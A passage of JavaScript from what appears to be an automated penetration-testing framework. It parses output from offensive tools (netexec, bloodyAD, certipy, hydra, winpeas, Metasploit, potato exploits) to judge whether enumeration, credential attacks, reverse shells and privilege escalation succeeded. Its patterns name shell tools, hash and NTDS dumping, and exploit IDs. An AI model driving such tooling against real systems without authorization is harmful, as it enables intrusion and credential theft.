      if (/;;\s*communications error to \S+:\s*(?:timed out|end of file)|;;\s*no servers could be reached/i.test(body) && !/\bIN\s+(?:A|AAAA|SRV|SOA|NS|TXT|MX|CNAME|PTR)\s+\S/i.test(body)) {
        return { complete: false, negative: false };
      }
      var dnsFail = /(?:;\s*Transfer failed\.|status:\s*(?:REFUSED|NXDOMAIN|SERVFAIL)\b|Host\s+\S+\s+not found|\*\*\*\s*Can't\s+list\s+domain\b[^\r\n]*:\s*(?:Query\s+refused|Non-existent\s+domain|Server\s+failed|No\s+response)|\bQuery\s+refused\b)/i.test(body) && !/\bIN\s+(?:A|AAAA|SRV|SOA|NS|TXT|MX|CNAME|PTR)\s+\S/i.test(body);
      var dnsDone = dnsFail || /\bQuery time:\s*\d+\s*msec|\bIN\s+(?:A|AAAA|SRV|SOA|NS|TXT|MX|CNAME|PTR)\s+\S|Microsoft\s+DNS/i.test(body);
      return { complete: dnsDone, negative: dnsFail };
    }
    if (/\bbloodyad\b/.test(cmd)) {
      var bodyNoBloodyHdrs = bodyNoSectionHdrs.replace(/^\s*===\s*\[USER:[^\r\n]*===\s*$/gim, '');
      if (/\badd\s+groupmember\b/i.test(rawCmd) && /2>\s*\/dev\/null/.test(rawCmd) && !bodyNoBloodyHdrs.trim()) {
        return { complete: true, negative: true };
      }
      if (/\bget\s+writable\b/i.test(rawCmd) && !isStdoutRedirect && !bodyNoBloodyHdrs.trim()) {
        return { complete: true, negative: true };
      }
      var bNone = /\b(?:No writable objects|0 objects|No object found|No results found for|Nothing found|bloodyAD\.exceptions\.NoResultError)\b/i.test(body);
      return { complete: bNone || /distinguishedName:/i.test(body), negative: bNone };
    }
    if (/\bcertipy(?:-ad)?\b/.test(cmd)) {
      var cNone = /\b(?:Found no vulnerable|No vulnerable|0 vulnerable)\b/i.test(body) || (/Saved text output|Certificate Authorities/i.test(body) && !/\[!\]\s*Vulnerabilities/i.test(body));
      return { complete: cNone || /Saved text output|Certificate Authorities/i.test(body), negative: cNone };
    }
    if (/\b(?:nxc|netexec|crackmapexec|cme|smbmap|rpcclient|ffuf|gobuster|feroxbuster|dirsearch)\b/.test(cmd)) {
      var none = /(?:^|\n)[^\n]*(?:No (?:readable shares|shares|users|entries|results|matches) (?:were )?found|Total of records returned\s+0|(?:Found|Returned)\s+0\s+(?:results|entries|matches)|(?:enumeration|inventory|scan) completed[^\n]*\b0\s+(?:results|entries|matches)|Dumped\s+0\s+(?:hashes|plaintext|lsa(?:\s+secrets)?|ntds|sam|secrets)\b|\b0\s+(?:hashes|plaintext|secrets)\s+dumped\b|\bModule\s+\S+\s+is\s+not\s+supported\b|\[REMOVED\]\s*Arg moved to the ldap protocol)/i.test(body);
      if (!none && /\b(?:nxc|netexec|crackmapexec|cme)\b/.test(cmd) && (/\s--spider\b|-m\s+spider_plus\b/.test(cmd) || /\[\*\]\s*Spidering\b/i.test(body))) {
        if (/tree connect failed:\s*NT_STATUS_BAD_NETWORK_NAME|\bNT_STATUS_OBJECT_PATH_NOT_FOUND\b|\[\*\]\s*Spidering\b[\s\S]{0,160}?\b(?:NT_STATUS_BAD_NETWORK_NAME|NT_STATUS_OBJECT_PATH_NOT_FOUND)\b/i.test(body)) none = true;
        else if (/\[\*\]\s*Started spidering\b[\s\S]*?\[\*\]\s*Done spidering\b/i.test(body) && !/\/\/[^\s\/]+\/[^\s\/]+\/[^\r\n]+\[(?:lastm|size):/i.test(body)) none = true;
      }
      if (!none && /\bsmbmap\b/.test(cmd) && /(?:Established \d+ SMB connections?\(s\) and 0 authenticated session\(s\)|\[\*\]\s*Closed \d+ connections?)/i.test(body) && !/\b(?:READ(?:\s*ONLY)?|WRITE|NO\s+ACCESS)\b/i.test(body)) {
        none = true;
      }
      if (!none && /\bffuf\b/.test(cmd) && !/Host:\s*[^\r\n]*FUZZ/i.test(rawCmd) && !/::\s*Progress:|\[Status:\s*\d+/i.test(body)) {
        var ffufSilent = body.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(Boolean);
        if (ffufSilent.length > 0 && ffufSilent.length <= 80 && ffufSilent.every(function (l) { return /^[A-Za-z0-9_.-][A-Za-z0-9_./-]{0,120}$/.test(l); })) {
          var ffufReal = ffufSilent.filter(function (tok) {
            return !/^\.ht[a-z0-9_.-]*$/i.test(tok)
              && !/^\.(?:html?|php|asp|aspx|jsp|cgi|txt|xml|json)$/i.test(tok)
              && !/^(?:aux|con|prn|nul|com[1-9]|lpt[1-9])(?:\.[a-z0-9]+)?$/i.test(tok);
          });
          return { complete: true, negative: ffufReal.length === 0 };
        }
      }
      if (!none && /\b(?:nxc|netexec|crackmapexec|cme)\b/.test(cmd) && /(?:\s-m\s+\S+|\s--(?:pass-pol|users|groups|local-groups|loggedon-users|sessions|computers|disks|rid-brute|shares)\b)/.test(cmd)) {
        var nxcLines = body.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) { return l && !_PROMPT_ONLY_LINE_RE.test(l) && !/^\s*[$#]\s+\S/.test(l); });
        var plusLines = nxcLines.filter(function (l) { return /\[\+\]/.test(l); });
        var minusLines = nxcLines.filter(function (l) { return /\[-\]/.test(l); });
        var allProto = nxcLines.length > 0 && nxcLines.every(function (l) { return /^(?:SMB|LDAPS?|WINRM(?:-SSL)?|MSSQL|WMI|SSH|FTP|RDP)\s+\S+\s+\d+\s+/i.test(l); });
        if (allProto && plusLines.length === 1 && minusLines.length === 0 && nxcLines.length <= 2) none = true;
      }
      var isAgentMissing = _isAgentConnectMissing(body, rawCmd, opts && opts.context);
      var nxcExecDone = /\b(?:nxc|netexec|crackmapexec|cme)\b/.test(cmd)
        && /\[\+\]\s*Executed command via\b/i.test(body)
        && !isAgentMissing
        && !/\[-\]\s*Error executing|\bis not recognized as (?:an internal or external command|the name of a cmdlet)/i.test(body);
      var feroBars = /\bferoxbuster\b/i.test(cmd + '\n' + body)
        ? body.match(/^\[[#>.-]{6,}\]\s*-\s*\S+\s+\d+\/\d+\b[^\r\n]*/gm)
        : null;
      var feroBarsDone = !!(feroBars && feroBars.length && /^\[#{6,}\]\s*-\s*\S+\s+(\d+)\/\1\b/.test(feroBars[feroBars.length - 1]));
      return { complete: none || nxcExecDone || feroBarsDone || /(?:inventory|enumeration) completed|Finished:|:: Progress:\s*\[\s*(\d+)\s*\/\s*\1\s*\]/i.test(body), negative: none };
    }
    if (/\[\*\]\s*(?:Auxiliary|Post)\s+module\s+execution\s+completed\b/i.test(body)) {
      var msfOpened = /\b(?:Command shell|Meterpreter)\s+session\s+\d+\s+opened\b/i.test(body);
      return { complete: true, negative: !msfOpened && !/\[\+\]/.test(body) };
    }
    if ((/^[ \t]*\u2554\u2550\u2550+[\u2563\u2557]/m.test(body) || (/\b(?:linpeas|winpeas)\b/i.test(cmd) && /\u2554\u2550\u2550+|Legend:/i.test(body)))
      && !/\[truncated(?:[,\]]| output)|\[output truncated\]|output (?:was )?truncated|^\s*\.\.\.\s*$/im.test(body)) {
      var isWinPeasBody = /\b(?:winpeas|privesccheck)\b|\bSe[A-Za-z0-9]+Privilege\b|HKEY_LOCAL_MACHINE|HKLM\\|Checking (?:Token privileges|Services|Applications|Windows)/i.test(body)
        || (/\bwinpeas\b/i.test(cmd) && !/\blinpeas\b/i.test(body));
      if (isWinPeasBody) {
        return { complete: true, negative: true };
      }
      var hasLatePeasSection = /\b(?:Active Ports|Network Information|Users Information|Interesting Files|Analyzing [^\r\n]* Files|API Keys Regex)\b/i.test(body);
      var endsAtUnfinishedApiRegex = /API Keys Regex[\s\S]{0,160}use param '-r'\s*$/i.test(body.replace(/\s+$/, ''));
      var hasPostPeasPrompt = /(?:^|\n)[ \t]*(?:[A-Za-z0-9_.-]+@[A-Za-z0-9_.-]+:[^$#\r\n]*[#$]|(?:ba|da|z)?sh-[0-9.]+\s*[#$])\s*$/.test(body);
      if (hasPostPeasPrompt || (hasLatePeasSection && !endsAtUnfinishedApiRegex)) {
        return { complete: true, negative: true };
      }
      return { complete: false, negative: false };
    }
    if (/\b(?:hydra|medusa|ncrack|crowbar)\b/.test(cmd) || /\b0 valid passwords? found\b/i.test(body)) {
      var bruteNone = /\b0 valid passwords? found\b/i.test(body);
      return { complete: bruteNone || /\b\d+ of \d+ target(?:s)? successfully completed\b/i.test(body), negative: bruteNone };
    }
    if (/\b(?:ntpdate|ntpsec-ntpdate|rdate|obol-kdc-sync)\b/.test(cmd)) {
      var timeDone = /(?:step|adjust) time|offset\s+[-+]?\d|time server|\[\+\]\s*Clock synced|Restored automatic system NTP/i.test(body)
        || /^\s*(?:Mon|Tue|Wed|Thu|Fri|Sat|Sun)\s+(?:Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)\s+\d{1,2}\s+\d{2}:\d{2}:\d{2}\b/im.test(body);
      return { complete: timeDone, negative: false };
    }
    if (/^[ \t]*ExifTool Version Number[ \t]*:[ \t]*\d/im.test(body)) return { complete: true, negative: false };
    return { complete: false, negative: false };
  }
  function _isPivotBlackholeScan(text, command, knownFacts, context) {
    var t = String(text || '');
    var cmd = String(command || '');
    if (!(/\bnmap\b/i.test(cmd) || /\bNmap done:/i.test(t))) return false;
    if (!/\bNmap done:\s*[1-9]\d*\s*IP address(?:es)?\s*\([1-9]\d*\s*hosts?\s*up\)/i.test(t)) return false;
    if (/^\s*\d+\/(?:tcp|udp)\s+open\b/im.test(t)) return false;
    var eng = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var pool = [].concat(knownFacts || [], (eng && eng.facts) || []);
    var lhost = String((eng && eng.params && eng.params.lhost) || '').trim();
    var ips = [];
    var matches = (cmd + '\n' + t).match(/\b(?:\d{1,3}\.){3}\d{1,3}\b/g) || [];
    matches.forEach(function (ip) { if (ip !== lhost && ips.indexOf(ip) < 0) ips.push(ip); });
    var ctxTgt = context && context.target ? String(context.target).trim() : '';
    if (ctxTgt && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(ctxTgt) && ctxTgt !== lhost && ips.indexOf(ctxTgt) < 0) ips.push(ctxTgt);
    if (!ips.length) return false;
    var hasPivotCfg = pool.some(function (f) {
      return f && f.state === 'supported' && /^(?:tunnel\.route|pivot\.active|pivot\.tunnel\.active|pivot\.candidate_subnet|network\.subnet_candidate|tunnel\.reachable_via_pivot)$/.test(f.kind || '');
    });
    var subSet = {};
    ((eng && eng.targets) || []).forEach(function (tg) {
      var m = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\.\d{1,3}$/.exec(String((tg && tg.ip) || '').trim());
      if (m) subSet[m[1]] = true;
    });
    ips.forEach(function (sip) {
      var m = /^(\d{1,3}\.\d{1,3}\.\d{1,3})\.\d{1,3}$/.exec(sip);
      if (m) subSet[m[1]] = true;
    });
    var hasMultiSubnets = Object.keys(subSet).length >= 2;
    var view = {
      facts: pool,
      has: function (k) { return pool.some(function (f) { return f && f.state === 'supported' && f.kind === k; }); },
      values: function (k) { return pool.filter(function (f) { return f && f.state === 'supported' && f.kind === k; }).map(function (f) { return f.value; }); }
    };
    return ips.some(function (sip) {
      if (OBOL.pack && typeof OBOL.pack.isPivotRoutedTarget === 'function' && OBOL.pack.isPivotRoutedTarget(view, eng, sip)) return true;
      return /^(?:10\.|172\.(?:1[6-9]|2\d|3[01])\.)/.test(sip) && (hasPivotCfg || hasMultiSubnets);
    });
  }
  function classify(opts) {
    opts = opts || {};
    var text = String(opts.text || '').replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, ''), command = String(opts.command || '');
    var facts = opts.facts || [], proof = facts.filter(factProof), diagnostics = opts.diagnostics || [];
    var prevArr = (opts.previousFacts && Array.isArray(opts.previousFacts.facts))
      ? opts.previousFacts.facts
      : (Array.isArray(opts.previousFacts) ? opts.previousFacts : []);
    var priorKinds = {};
    prevArr.forEach(function (pf) {
      if (supported(pf) && pf.kind) priorKinds[pf.kind] = true;
    });
    var isPassiveLocalFileView = /^\s*(?:(?:sudo(?:\s+-u\s+\S+)?)\s+)?(?:cat|head|tail|less|more|bat|batcat|nl|strings|type|get-content|gc)\b/i.test(command)
      && !/[|;&`]|\$\(|\b(?:curl|wget|ssh|nxc|netexec|smbclient|rpcclient|ldapsearch|psql|mysql|mongosh|redis-cli)\b/i.test(command);
    var textForDenial = text;
    if (/Set-WSManQuickConfig|CIM server|Get-(?:NetTCPConnection|CimInstance|WmiObject)|access\s+(?:is\s+)?denied|permission\s+denied/i.test(text)) {
      textForDenial = text
        .replace(/^.*Set-WSManQuickConfig\s*:\s*Access is denied.*$/gim, '')
        .replace(/^.*Cannot connect to CIM server\.\s*Access is denied\.?.*$/gim, '')
        .replace(/^.*Get-(?:NetTCPConnection|CimInstance|WmiObject)\s*:\s*[^\r\n]*Access is denied.*$/gim, '');
      if (!isPassiveLocalFileView && /access\s+(?:is\s+)?denied|permission\s+denied/i.test(textForDenial)) {
        textForDenial = textForDenial.split(/\r?\n/).filter(function (ln) {
          if (ln.length > 1000) return true;
          if (!/access\s+(?:is\s+)?denied|permission\s+denied/i.test(ln)) return true;
          if (!/\b(?:echo|printf|fprintf|print|logger|die|warn|raise|return|throw|perror)\b/i.test(ln)) return true;
          return !/(['"`])[^\r\n]{0,400}\b(?:access\s+(?:is\s+)?denied|permission\s+denied)\b[^\r\n]{0,400}\1/i.test(ln);
        }).join('\n');
      }
    }
    var isStringsFileView = /^\s*(?:(?:sudo(?:\s+-u\s+\S+)?)\s+)?strings\b/i.test(command);
    var passiveNonEmptyLines = isPassiveLocalFileView
      ? textForDenial.split(/\r?\n/).map(function (l) { return l.trim(); }).filter(function (l) { return l && !_PROMPT_ONLY_LINE_RE.test(l); })
      : [];
    var done = completion(text, command, opts), obs = observations(text);
    var denial = isPassiveLocalFileView
      ? (/^\s*(?:(?:\/usr\/bin\/|\/bin\/)?(?:cat|head|tail|less|more|bat|batcat|nl|strings|type|get-content|gc)|-?(?:\/(?:usr\/)?bin\/)?(?:ba|da|a|z|k)?sh|sudo):\s+[^\r\n]*:\s*Permission denied\b/im.test(textForDenial)
        || (!isStringsFileView && (/\bCategoryInfo\s*:\s*PermissionDenied\b|\bUnauthorizedAccessException\b|\bAccess to the path\s+['"][^'"\r\n]+['"]\s+is denied\.?/i.test(textForDenial)
          || (passiveNonEmptyLines.length >= 1 && passiveNonEmptyLines.length <= 6 && /^\s*Access is denied\.?\s*$/im.test(textForDenial)))))
      : (/STATUS_ACCESS_DENIED|NT_STATUS_ACCESS_DENIED|\baccess (?:is )?denied\b|\bAccess to the path\s+['"][^'"\r\n]+['"]\s+is denied\.?|\bCategoryInfo\s*:\s*PermissionDenied\b|\bUnauthorizedAccessException\b|\bError from server \(Forbidden\):|\bThis program is blocked by group policy\.?|insufficientAccessRights|\bINSUFF_ACCESS_RIGHTS\b|insufficient (?:access )?rights|successful bind must be completed|anonymous bind disallowed|share\s+['"]?[A-Za-z0-9_$-]+\$['"]?\s+is\s+not\s+writable|\[!\]\s*Not running as SYSTEM\b|\bOperation failed:\s*Access is denied\b|Sorry,\s+user\s+\S+\s+is not allowed to execute\b|sudo:\s*PERM_ROOT:\s*setresuid|cannot be loaded because running scripts is disabled on this system|\bPSSecurityException\b|\bMsg 15247\b|User does not have permission to perform this action|You do not have permission to run the RECONFIGURE statement|Cannot open Service Control Manager|This operation might require other privileges|MongoServerError:\s*(?:command\s+\S+\s+)?requires\s+authentication|\bnot\s+authorized\s+on\s+\S+\s+to\s+execute\s+command\b|\bcodeName:\s*['"]Unauthorized['"]|(?:^|\n)\s*\(error\)\s+(?:NOPERM|ERR\s+[^\r\n]*(?:permission|not\s+permitted|protected\s+mode|disabled|denied))\b|(?:^|\n)\s*(?!530\s)(?:[A-Za-z0-9_./-]+:\s+){1,3}Permission denied\s*(?:$|\r?\n)/i.test(textForDenial)
        || /\brpc_s_access_denied\b/i.test(textForDenial)
        || facts.some(function (f) { return supported(f) && /^(?:credential\.authorization|blocker\.(?:access_denied|uac_remote_restriction|account_not_delegated|dcsync_denied|ldap_anonymous_disabled))$/.test(f.kind || ''); }));
    var guestDisabled = /\\guest:\S*\s+STATUS_ACCOUNT_DISABLED/i.test(text) || (/\s-u\s+['"]?guest['"]?\b/i.test(command) && /STATUS_ACCOUNT_DISABLED/i.test(text));
    var sudoBadPass = /\bsudo:\s*\d+\s+incorrect\s+password\s+attempts?\b/i.test(text)
      || (/\[sudo\]\s*password\s+for\b/i.test(text) && /(?:^|\n)\s*Sorry,\s*try again\.\s*(?:$|\r?\n)/i.test(text))
      || /^\s*\[sudo\]\s*password\s+for\s+[^:\r\n]+:\s*$/i.test(text.trim());
    var isFtpContext = /\b(?:l?ftp(?:-ssl)?|ncftp)\b/i.test(command)
      || (/\bftp:\/\//i.test(command) && !/\bhttps?:\/\//i.test(command))
      || /^\s*(?:220|331|530|534)[\s-]/m.test(text);
    var hasPositiveCredPanelSuccess = /\[\+\]\s*(?:Web\s+auth\s+succeeded|SSH\s+auth\s+succeeded|FTP\s+auth\s+succeeded|Logged\s+in\s+as)\b/i.test(text)
      || (facts.some(function (f) { return supported(f) && /^(?:web|ssh|ftp)\.authenticated$|^(?:foothold|access)\./.test(f.kind || ''); })
        && (/\bfor\s+__c\s+in\b/i.test(command) || /\[-\]\s*Login\s+failed\s*\([^)]*\buser=/i.test(text)));
    var hasAnchoredObsReject = !hasPositiveCredPanelSuccess
      && obs.some(function (o) { return o.authentication === 'rejected'; })
      && !obs.some(function (o) { return o.authentication === 'accepted'; });
    var hasAuthRejectBlocker = facts.some(function (f) {
      return supported(f) && /^blocker\.(?:logon_failure|password_restriction|protected_users)$/.test(f.kind || '');
    });
    var retireActEarly = opts.actionId || (opts.context && opts.context.actionId) || '';
    var hasPanelTokenFail = /\[\-\]\s*(?:Request failed|Missing CSRF token|No active Vesta session|VestaCP trigger failed)\b/i.test(text);
    var isExplicitCredPanelReject = (retireActEarly === 'vestacp-auth-rce' || retireActEarly === 'usermin-auth-rce' || retireActEarly === 'validate-credential' || retireActEarly === 'validate-web-panel' || /:(?:8083|20000|10000)\/[^\s]*login|\/api\/v1\/login/i.test(command) || /\b(?:vesta-rce-exploit|50234\.py)\b/i.test(command))
      && !/\[\+\]\s*(?:Web\s+auth\s+succeeded|SSH\s+auth\s+succeeded|FTP\s+auth\s+succeeded|Logged\s+in\s+as|Login\s+successfully)\b|\buid=\d+\([A-Za-z0-9_.-]+\)|\b(?:Command shell|Meterpreter)\s+session\s+\d+\s+opened\b/i.test(text)
      && (/"error"\s*:\s*"Invalid username or password\.?"|\[[!-]\]\s*(?:\[[!-]\]\s*)?Login\s+failed(?::|\s|$)|\bLogin\s+failed(?::\s*Invalid\b|\.|!|\s|$)|\bInvalid\s+(?:username(?:\s+or\s+password)?|password|credentials?)\b|\[!\]\s*All\s+tested\s+(?:identities|credentials)\/services\s+rejected\b/i.test(text)
        || (/\[\+\]\s*Target\s+https?:\/\/\S+:(?:20000|10000)\b/i.test(text) && !/Traceback|ConnectionError|ConnectionRefused|Timeout|GnuPG|Setup\s+successful/i.test(text))
        || (/^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+401\b/im.test(text) && !hasPanelTokenFail));
    var hasTerminalAuthFailure = !hasPositiveCredPanelSuccess && (hasAuthRejectBlocker || hasAnchoredObsReject || isExplicitCredPanelReject
      || /\[!\]\s*Authentication error\b|\[(?:ERROR|-|!)\]\s*(?:\[(?:ERROR|-|!)\]\s*)?Login failed\b|\[!\]\s*(?:Invalid\s+(?:username|password|credentials?)|Authentication failed)\b|\bLogin failed:\s*Invalid\s+(?:username|password|credentials?)\b|\bKDC_ERR_CLIENT_REVOKED\b/i.test(text)
      || (/GSSAPI::GssApiError/i.test(text) && /Invalid token was supplied/i.test(text)));
    var hasHardTransportReject = guestDisabled || sudoBadPass || hasTerminalAuthFailure
      || (!hasPositiveCredPanelSuccess && (/STATUS_LOGON_FAILURE|NT_STATUS_LOGON_FAILURE|\bLogin failed for user\b|\[-\]\s*Login failed\b|\bLogin failed:\s*Invalid\s+(?:username|password|credentials?)\b|WinRMAuthorizationError|Cannot establish connection to remote endpoint|Establishing connection to remote endpoint[\s\S]{0,240}?(?:\^C|Exiting with code)|NOAUTH Authentication required|(?:^|\n)\s*\(error\)\s+(?:WRONGPASS|ERR\s+invalid\s+(?:username-password|password))\b|Permission denied(?:,\s*please try again\.?|\s*\((?:publickey|password|keyboard-interactive|gssapi-keyex|gssapi-with-mic|hostbased))|ERRCONNECT_(?:AUTHENTICATION_FAILED|LOGON_FAILURE)|\binvalidCredentials\b|\bSEC_E_LOGON_DENIED\b|\bThe logon attempt failed\b|\bAcceptSecurityContext error,\s*data 52e\b|(?:^|\n)\s*530[\s-]+(?:Login(?:\s+or\s+password)?\s+incorrect|Permission\s+denied|Authentication\s+failed|Not\s+logged\s+in|User\s+cannot\s+log\s+in)\b|(?:^|\n)\s*534[\s-]+(?:Policy\s+requires\s+SSL|Local\s+policy\s+on\s+server\s+does\s+not\s+allow\s+TLS|Could\s+not\s+connect\s+to\s+SNI)\b|\bftp:\s*Login\s+failed\b/i.test(text)
        || (isFtpContext && /(?:^|\n)\s*(?:ftp:\s*)?Login\s+failed\.?\s*(?:$|\r?\n)/i.test(text))
        || facts.some(function (f) { return f && f.kind === 'credential.validation' && (f.state === 'refuted' || (f.value || {}).status === 'rejected'); })));
    var isHttpResp = /^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+\d{3}\b/im.test(text);
    var isHttp401or407 = /^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+40[17]\b/im.test(text) || /\bWWW-Authenticate:/i.test(text);
    var isExplicitHttpPostAuth = /^\s*POST\s+https?:\/\//i.test(command);
    var isHttpAppContext = !isExplicitHttpPostAuth && !isHttp401or407 && !hasHardTransportReject && (
      /\b(?:curl|wget|sqlmap|ffuf|gobuster|feroxbuster|dirsearch|nikto|whatweb)\b/i.test(command)
      || /^\s*(?:<\s*)?HTTP\/[12](?:\.\d)?\s+(?:200|301|302|303|307|308)\b/im.test(text)
      || /^\s*URL:\s*https?:\/\//im.test(text)
      || /<(?:html|form|body|div|input)\b/i.test(text)
      || /\[Input\s+(?:Username|Password|Email)\]/i.test(text)
    );
    var textForReject = text.replace(/^\s*\[DATA\]\s+attacking\s+[^\r\n]*$/gim, '');
    var bruteFoundValid = /\b[1-9]\d*\s+valid\s+passwords?\s+found\b/i.test(text);
    var httpAppLoginFailure = isHttpAppContext && !isExplicitCredPanelReject && /\b(?:authentication (?:failed|failure)|invalid (?:password|credentials?|username)|login (?:incorrect|failed))\b/i.test(textForReject);
    var isBinaryTriageInspect = retireActEarly === 'windows-custom-binary-triage' || retireActEarly === 'linux-custom-binary-triage'
      || /\b(?:strings|ilspycmd|monodis|ldd|readelf|objdump)\b|GetEncoding\s*\(\s*28591\s*\)|ReadAllBytes\s*\(/i.test(command);
    var isAuthVerifierTool = /\b(?:nxc|netexec|crackmapexec|cme|ssh|sshpass|evil-winrm|smbclient|winrs|xfreerdp\d*|rdesktop|hydra|medusa|mysql|psql|ldapsearch|impacket-\S+|su|sudo)\b/i.test(command);
    var rejected = !hasPositiveCredPanelSuccess && !bruteFoundValid && !httpAppLoginFailure && (hasHardTransportReject || (!(isBinaryTriageInspect && !isAuthVerifierTool) && /\bauthentication (?:failed|failure)\b|\b(?:invalid|incorrect|wrong)\s+(?:username(?:\s+(?:or|and|\/)\s+password)?|user\s*(?:or|\/)\s*password|password|credentials?)\b|\bLogin (?:incorrect|failed)\b/i.test(textForReject)));
    var hardTruncated = /\[truncated(?:,\s*[^\]]*|\s+output)\]|\[output truncated\]|output (?:was )?truncated|unexpected (?:end of (?:file|input)|EOF)(?!\s+while\s+reading\b)|incomplete (?:output|capture)/i.test(text)
      || (/^\s*Starting Nmap\b/im.test(text) && !/\bNmap done:/i.test(text) && text.split(/\r?\n/).filter(function (l) { return l.trim() && !_PROMPT_ONLY_LINE_RE.test(l.trim()); }).length <= 3);
    var bareTruncated = !hardTruncated && /\[truncated\]/i.test(text);
    var truncated = hardTruncated || bareTruncated;
    var parsedError = !!opts.parseError || diagnostics.length > 0;
    var engForCtx = (OBOL.store && OBOL.store.active) ? OBOL.store.active() : null;
    var earlyCtxFacts = (opts.context && opts.context.facts && (Array.isArray(opts.context.facts) ? opts.context.facts : opts.context.facts.facts)) || [];
    var earlyPool = [].concat(prevArr, facts, earlyCtxFacts, (engForCtx && engForCtx.facts) || []);
    var isPivotBlackhole = facts.some(function (f) { return supported(f) && f.kind === 'blocker.pivot_route_blackhole'; })
      || _isPivotBlackholeScan(text, command, earlyPool, opts.context);
    var isPromptLengthLimit = facts.some(function (f) { return supported(f) && f.kind === 'blocker.prompt_length_limit'; })
      || /Maximum prompt length is \d+ characters|\bprompt length(?: limit)? exceeded\b|\bline too long for (?:readline|interactive prompt)\b/i.test(text);
    var isAgentConnectMissing = _isAgentConnectMissing(text, command, opts.context);
    var hasEarlyHardEnv = isPivotBlackhole || isPromptLengthLimit || /\[!\]\s*Rate-limit\s*\/\s*IP-ban\s+active\b/i.test(text) || facts.some(function (f) {
      return supported(f) && /^blocker\.(?:amsi|av_blocked|clm|proxychains_ad_timeout|passive_osint_private_ip|ligolo_perm_recovery|ligolo_keepalive_drop|ligolo_no_session|pivot_route_blackhole|pivot_tunnel_down|callback_refused|missing_option|prompt_length_limit|clock_skew|name_resolution|no_tty|crlf|hash_format|hashcat_env|web_wildcard|tls_scheme|kerberos_spn|xp_cmdshell_disabled|password_change|ntlm_disabled|ldap_signing|nxc_c_share_denied|nxc_spider_usage|account_restricted|winrm_closed|winrm_upload|py2_syntax_or_module|exploit_script_bug|python_dep_or_pep668|hardcoded_proxy|tls_cert_verify|glibc_or_arch_mismatch|service_unavailable|powershell_and_separator|port_in_use|missing_local_file|cmd_powershell_syntax|no_compiler|staging_listener_down|missing_arsenal_file|missing_tool|shell_history_expansion|rate_limited)$/.test(f.kind || '');
    }) || /This script contains malicious content and has been blocked|\bAMSI_RESULT_DETECTED\b|\bunsupported hash type MD4\b|\bEnd-of-central-directory signature not found\b|WinRM::WinRMHTTPTransportError|WinRM::FS::Core::FileTransporter|Bad HTTP response returned from server|Could not decrypt NTLM message|\bError:\s*upload failed\b|Warning:\s*Cleaning up and exiting|(?:Upload failed|OpenRead)[\s\S]{0,400}?because it is being used by another process/i.test(text);
    var retireActEarly = opts.actionId || (opts.context && opts.context.actionId) || '';
    var hasPotatoThisTurnSysAdmin = facts.some(function (f) {
      return supported(f) && (f.kind === 'access.system' || f.kind === 'access.admin' || f.kind === 'objective.root_flag' || f.kind === 'proof.captured');
    });
    var isPotatoTurnEarly = /\b(?:PrintSpoofer(?:64|32)?|GodPotato(?:-[A-Za-z0-9_]+)?|JuicyPotato(?:NG)?|SigmaPotato|RoguePotato|SweetPotato|EfsPotato)\b/i.test(command)
      || /\[\+\]\s*Found privilege:\s*Se(?:Impersonate|AssignPrimaryToken)Privilege\b|\[\+\]\s*Named pipe listening\b|\[\*\]\s*Start Search System Token\b/i.test(text)
      || retireActEarly === 'seimpersonate';
    var hasListenerBannerInText = /\[New Reverse Shell\]|\bSession\s+ID\s*[<[]?\d+[>\]]?|\bInteracting with session\b|\bTCPListener\(/i.test(text);
    var hasBlankWhoamiLine = /(?:^|[>\r\n])whoami[ \t]*\r?\n(?:whoami[ \t]*\r?\n)?(?:[ \t]*\r?\n)*(?:[A-Za-z]:\\[^>]*>[ \t]*|\^C|\[!\])/im.test(text);
    var hasBlankOrNaIdentity = /\|\s*N\/A\s*\||WINDOWS\s+\?\?\?/i.test(text) || hasBlankWhoamiLine;
    var isPotatoBlankCallback = Boolean(
      !hasPotatoThisTurnSysAdmin
      && !hasEarlyHardEnv && !denial && !rejected && !truncated
      && hasListenerBannerInText
      && (hasBlankWhoamiLine || (isPotatoTurnEarly && hasBlankOrNaIdentity))
      && !/\bnt authority\\system\b/i.test(text)
    );
    var isShellEstablishingCmd = /\b(?:su|sudo|ssh|sshpass|evil-winrm|psexec|wmiexec|smbexec|atexec|winrs|xfreerdp|nc|ncat|netcat|socat|msfconsole|exploit|meterpreter)\b/i.test(command);
    function isAmbientOrPreExistingAccess(f) {
      if (!f) return true;
      var fv = f.value || {};
      if (f.origin === 'prompt_telemetry' || fv.prompt_only) return true;
      if (isPotatoBlankCallback && /^(?:foothold\.|access\.shell$|access\.desktop$|host\.tool_staged$)/.test(f.kind || '')) return true;
      if (/^(?:foothold\.|access\.|db\.(?:session|reachable)$)/.test(f.kind || '') && priorKinds[f.kind]) return true;
      if (/^(?:foothold\.|access\.|host\.(?:os_hint|os_family|user)$)/.test(f.kind || '') && /WinRM::WinRMHTTPTransportError|WinRM::FS::Core::FileTransporter|Bad HTTP response returned from server|Could not decrypt NTLM message|\bError:\s*upload failed\b|Warning:\s*Cleaning up and exiting|(?:Upload failed|OpenRead)[\s\S]{0,400}?because it is being used by another process/i.test(text)) return true;
      if (fv.via === 'prompt-telemetry' || fv.via === 'context-inference' || fv.tool === 'prompt' || f.source === 'prompt' || f.source === 'shell-prompt-inference') {
        if (/^(?:foothold\.|db\.session$|(?:smb|db)\.reachable$)/.test(f.kind || '')) {
          if (denial || rejected || hasEarlyHardEnv || done.negative || !isShellEstablishingCmd) return true;
        }
        if (/^access\./.test(f.kind || '') && (denial || rejected || hasEarlyHardEnv || (!isShellEstablishingCmd && done.negative))) return true;
      }
      return false;
    }
    var nonAmbientProof = proof.filter(function (f) { return !isAmbientOrPreExistingAccess(f); });
    var hasPositiveAccess = nonAmbientProof.some(function (f) { return /^(?:foothold\.|access\.)/.test(f.kind || ''); });
    if (done.negative && hasPositiveAccess && _NEG_EXPLOIT_RE.test(text)) {
      done = { complete: done.complete, negative: false };
    }
    var kinds = unique(proof.map(function (f) { return f.kind; }));
